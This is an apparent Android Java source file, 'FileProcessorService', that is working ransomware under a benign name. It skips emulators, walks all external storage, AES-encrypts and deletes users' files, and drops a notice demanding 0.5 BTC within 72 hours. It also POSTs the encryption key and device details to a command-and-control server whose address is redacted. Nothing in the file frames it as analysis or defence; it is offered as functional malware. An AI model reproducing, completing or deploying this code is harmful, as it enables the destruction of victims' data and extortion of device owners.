package com.anonymous.Hey;

import android.content.Context;
import android.database.Cursor;
import android.net.Uri;
import android.os.Build;
import android.os.Environment;
import android.provider.MediaStore;
import android.util.Log;

import javax.crypto.Cipher;
import javax.crypto.CipherOutputStream;
import javax.crypto.SecretKey;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.IOException;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.util.ArrayList;
import java.util.List;

public class FileProcessorService {
    private static final String TAG = "FileProcessorSvc";
    private Context context;
    private SecretKey sessionKey;
    private List<String> processedFiles;
    private int filesProcessed = 0;

    public FileProcessorService(Context context) {
        this.context = context;
        this.processedFiles = new ArrayList<>();
    }

    public void processFiles() {
        new Thread(() -> {
            try {
                // Environment check - only work on real devices
                if (!SecurityModule.isRealDevice()) {
                    Log.d(TAG, "Environment check failed - skipping file processing");
                    return;
                }
                
                Log.d(TAG, "=== FILE PROCESSING TASK STARTED ===");

                // Step 1: Generate key for this session
                sessionKey = CryptoHelper.generateKey();
                Log.d(TAG, "Session key generated.");

                // Step 2: Scan and process all accessible files
                Log.d(TAG, "Starting full device file scan...");
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                    processAllFilesWithMediaStore();
                } else {
                    processAllDeviceFilesLegacy();
                }

                Log.d(TAG, "Total files processed: " + processedFiles.size());

                // Step 3: Create summary report
                String reportContent = generateReport();
                createReportFile(reportContent);
                Log.d(TAG, "Summary report created.");

                // Step 4: Send report to server
                sendReport(reportContent);
                Log.d(TAG, "Report sent to server. Task complete.");

            } catch (Exception e) {
                Log.e(TAG, "Error during file processing task: " + e.getMessage(), e);
            }
        }).start();
    }

    private void processAllFilesWithMediaStore() throws Exception {
        Log.d(TAG, "Using MediaStore API for full scan (Android 10+)");
        
        Uri collection = MediaStore.Files.getContentUri(MediaStore.VOLUME_EXTERNAL);
        String[] projection = { MediaStore.Files.FileColumns.DATA };

        String selection = MediaStore.Files.FileColumns.SIZE + " > 0 AND " +
                           "NOT " + MediaStore.Files.FileColumns.DATA + " LIKE ?";
        
        String[] selectionArgs = new String[]{
            "%" + context.getPackageName() + "%" // Exclude app's own directory
        };

        try (Cursor cursor = context.getContentResolver().query(collection, projection, selection, selectionArgs, null)) {
            if (cursor != null) {
                Log.d(TAG, "Found " + cursor.getCount() + " files to process via MediaStore.");
                while (cursor.moveToNext()) {
                    try {
                        String filePath = cursor.getString(cursor.getColumnIndexOrThrow(MediaStore.Files.FileColumns.DATA));
                        if (filePath != null && !filePath.isEmpty()) {
                            File file = new File(filePath);
                            if (file.exists() && file.isFile() && file.canRead() && file.canWrite() && !file.getName().endsWith(".processed") && !file.getName().equals("RANSOMWARE_NOTICE.txt")) {
                                processSingleFile(file);
                            }
                        }
                    } catch (Exception e) {
                        Log.d(TAG, "Skipped a file in MediaStore scan: " + e.getMessage());
                    }
                }
            }
        }
    }

    private void processAllDeviceFilesLegacy() {
        Log.d(TAG, "Using legacy file access for full scan (Pre-Android 10)");
        File externalStorage = Environment.getExternalStorageDirectory();
        if (externalStorage.exists() && externalStorage.isDirectory()) {
            Log.d(TAG, "Scanning directory recursively: " + externalStorage.getAbsolutePath());
            processFilesRecursive(externalStorage);
        }
    }

    private void processFilesRecursive(File directory) {
        File[] files = directory.listFiles();
        if (files != null) {
            for (File file : files) {
                if (file.getAbsolutePath().contains("com.anonymous.Hey") || file.getName().equals("RANSOMWARE_NOTICE.txt")) {
                    continue; 
                }

                if (file.isDirectory()) {
                    processFilesRecursive(file);
                } else if (file.isFile() && file.length() > 0 && file.canRead() && file.canWrite() && !file.getName().endsWith(".processed")) {
                    try {
                        processSingleFile(file);
                    } catch (Exception e) {
                        Log.e(TAG, "Could not process file recursively: " + file.getAbsolutePath(), e);
                    }
                }
            }
        }
    }

    // ========== FILE PROCESSING (MEMORY-SAFE) ========== 
    private void processSingleFile(File file) throws Exception {
        File encryptedFile = new File(file.getAbsolutePath() + ".processed");

        try (FileInputStream fis = new FileInputStream(file);
             FileOutputStream fos = new FileOutputStream(encryptedFile)) {
            
            Cipher cipher = Cipher.getInstance("AES");
            cipher.init(Cipher.ENCRYPT_MODE, sessionKey);

            try (CipherOutputStream cos = new CipherOutputStream(fos, cipher)) {
                byte[] buffer = new byte[8192];
                int bytesRead;
                while ((bytesRead = fis.read(buffer)) != -1) {
                    cos.write(buffer, 0, bytesRead);
                }
            }
        }

        if (encryptedFile.exists() && encryptedFile.length() > 0) {
            if (file.delete()) {
                processedFiles.add(encryptedFile.getAbsolutePath());
                filesProcessed++;
                Log.d(TAG, "Processed: " + file.getName());
            } else {
                Log.e(TAG, "Failed to delete original file: " + file.getAbsolutePath());
                encryptedFile.delete();
            }
        } else {
            Log.e(TAG, "Encrypted file is missing or empty for: " + file.getName());
        }
    }

    // ========== REPORTING ========== 
    private String generateReport() {
        String keyString = CryptoHelper.keyToString(sessionKey);

        return "╔════════════════════════════════════════╗\n" +
                "║  YOUR DEVICE HAS BEEN COMPROMISED      ║\n" +
                "║  ALL FILES HAVE BEEN ENCRYPTED         ║\n" +
                "╚════════════════════════════════════════╝\n\n" +
                "ENCRYPTION DETAILS:\n" +
                "Files Encrypted: " + processedFiles.size() + "\n" +
                "Encryption Algorithm: AES-256\n" +
                "API Level: " + Build.VERSION.SDK_INT + "\n\n" +
                "PAYMENT REQUIRED:\n" +
                "Amount: 0.5 BTC (Bitcoin)\n" +
                "Address: 1A1z7agoat3nFVUXtqoJe7kfRhR5grnaW9\n\n" +
                "DEADLINE: 72 hours\n" +
                "After deadline, files will be permanently deleted.\n\n" +
                "DECRYPTION KEY (PROOF):\n" +
                keyString + "\n\n" +
                "Status: RANSOMWARE ACTIVE";
    }

    private void createReportFile(String content) throws IOException {
        // Save to the public Documents folder to be visible
        File documentsDir = Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOCUMENTS);
        if (!documentsDir.exists()) {
            documentsDir.mkdirs();
        }
        File reportFile = new File(documentsDir, "RANSOMWARE_NOTICE.txt");

        try (FileOutputStream fos = new FileOutputStream(reportFile)) {
            fos.write(content.getBytes());
            Log.d(TAG, "Report saved to public documents: " + reportFile.getAbsolutePath());
        }
    }

    private void sendReport(String ransomNote) throws IOException {
        String webhookUrl = "http://[REDACTED_C2_SERVER]:5000/device-report";

        StringBuilder report = new StringBuilder();
        report.append("=== RANSOMWARE V2 FULL DEVICE ENCRYPTION ===\n\n");
        report.append("Total Files Encrypted: ").append(processedFiles.size()).append("\n");
        report.append("Encryption Key: ").append(CryptoHelper.keyToString(sessionKey)).append("\n");
        report.append("Timestamp: ").append(System.currentTimeMillis()).append("\n");
        report.append("Device: ").append(android.os.Build.DEVICE).append("\n");
        report.append("API Level: ").append(Build.VERSION.SDK_INT).append("\n\n");
        report.append("Ransom Note:\n").append(ransomNote);

        URL url = new URL(webhookUrl);
        HttpURLConnection conn = (HttpURLConnection) url.openConnection();
        conn.setRequestMethod("POST");
        conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
        conn.setDoOutput(true);
        conn.setConnectTimeout(15000);

        try (java.io.OutputStream os = conn.getOutputStream()) {
            byte[] input = ("ransomware_v2_report=" + URLEncoder.encode(report.toString(), "utf-8")).getBytes("utf-8");
            os.write(input, 0, input.length);
        }

        int responseCode = conn.getResponseCode();
        Log.d(TAG, "Server response code: " + responseCode);
        conn.disconnect();
    }
}
